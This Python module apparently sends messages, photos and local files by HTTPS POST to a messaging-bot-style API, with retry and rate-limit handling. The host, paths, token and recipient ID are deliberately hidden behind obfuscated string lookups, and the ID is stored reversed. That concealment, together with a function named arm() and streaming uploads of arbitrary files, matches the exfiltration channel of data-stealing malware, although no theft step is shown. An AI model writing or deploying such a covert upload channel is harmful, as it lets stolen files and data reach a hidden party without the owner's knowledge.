import http.client
import json
import mimetypes
import os
import time
import urllib.parse
import urllib.request
import uuid

from . import ev


def _tok():
    return ev.s("t1") + ev.s("t2")


def _cid():
    return ev.s("c1")[::-1]


def _host():
    return ev.s("pr") + ev.s("h1")


def _path(method):
    return ev.s("p1") + _tok() + ev.s("p2") + ev.s(method)


def _json(raw):
    try:
        return json.loads((raw or b"").decode("utf-8", "replace"))
    except Exception:
        return {"ok": False, "description": ev.s("v4")}


def _hold(payload, n):
    try:
        if isinstance(payload, dict):
            par = payload.get(ev.s("j5")) or {}
            if isinstance(par, dict) and par.get(ev.s("j4")):
                return float(par[ev.s("j4")]) + 0.5
    except Exception:
        pass
    return min(8.0, 1.5 * (n + 1))


def tx(method, fields=None, files=None, tries=4):
    fields = fields or {}
    files = files or {}
    last = {"ok": False, "description": ev.s("v5")}

    for n in range(tries):
        if not files:
            try:
                blob = urllib.parse.urlencode({k: str(v) for k, v in fields.items()}).encode("utf-8")
                req = urllib.request.Request(
                    _host() + _path(method),
                    data=blob,
                    headers={ev.s("v1"): ev.s("v2")},
                )
                with urllib.request.urlopen(req, timeout=60) as resp:
                    payload = _json(resp.read())
            except Exception as exc:
                payload = {"ok": False, "description": str(exc)}
            if payload.get("ok"):
                return payload
            last = payload
            if payload.get(ev.s("j3")) == 429:
                time.sleep(_hold(payload, n))
            elif n < tries - 1:
                time.sleep(1.5 * (n + 1))
            continue

        edge = "----" + uuid.uuid4().hex
        parts = []
        for key, val in fields.items():
            parts.append(
                ('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n' % (edge, key)).encode("utf-8")
                + str(val).encode("utf-8")
                + b"\r\n"
            )
        meta = []
        for key, (name, path) in files.items():
            try:
                size = os.path.getsize(path)
            except Exception:
                return {"ok": False, "description": ev.s("v6") + os.path.basename(path)}
            kind = mimetypes.guess_type(name)[0] or ev.s("v7")
            head = (
                '--%s\r\nContent-Disposition: form-data; name="%s"; filename="%s"\r\nContent-Type: %s\r\n\r\n'
                % (edge, key, name, kind)
            ).encode("utf-8")
            meta.append((head, path))
            parts.append(head)
        tail = ("--%s--\r\n" % edge).encode("utf-8")
        total = sum(len(p) for p in parts) + sum(os.path.getsize(p) + 2 for _, p in meta) + len(tail)

        try:
            conn = http.client.HTTPSConnection(ev.s("h1"), timeout=180)
            conn.putrequest("POST", _path(method))
            conn.putheader(ev.s("v1"), ev.s("v3") + edge)
            conn.putheader("Content-Length", str(total))
            conn.endheaders()
            for part in parts:
                conn.send(part)
            for _, path in meta:
                with open(path, "rb") as fh:
                    while True:
                        chunk = fh.read(256 * 1024)
                        if not chunk:
                            break
                        conn.send(chunk)
                conn.send(b"\r\n")
            conn.send(tail)
            payload = _json(conn.getresponse().read())
            conn.close()
        except Exception as exc:
            payload = {"ok": False, "description": str(exc)}

        if payload.get("ok"):
            return payload
        last = payload
        if payload.get(ev.s("j3")) == 429:
            time.sleep(_hold(payload, n))
        elif n < tries - 1:
            time.sleep(2.0 * (n + 1))

    return last


def arm():
    raw = _tok()
    uid = _cid()
    ok = (
        raw.count(":") == 1
        and raw.split(":")[0].isdigit()
        and len(raw.split(":")[1]) >= 30
        and uid.isdigit()
        and 8 <= len(uid) <= 14
    )
    return ok


def msg(text, cid=None):
    return tx("m2", {ev.s("f1"): cid or _cid(), ev.s("f2"): text, ev.s("f6"): ev.s("j6")})


def pic(path, cap="", cid=None):
    body = {ev.s("f1"): cid or _cid()}
    if cap:
        body[ev.s("f3")] = cap[:1000]
    return tx("m3", body, {ev.s("f4"): (os.path.basename(path), path)})


def doc(path, cap="", cid=None):
    body = {ev.s("f1"): cid or _cid()}
    if cap:
        body[ev.s("f3")] = cap[:1000]
    return tx("m4", body, {ev.s("f5"): (os.path.basename(path), path)})


def ping():
    return tx("m1")
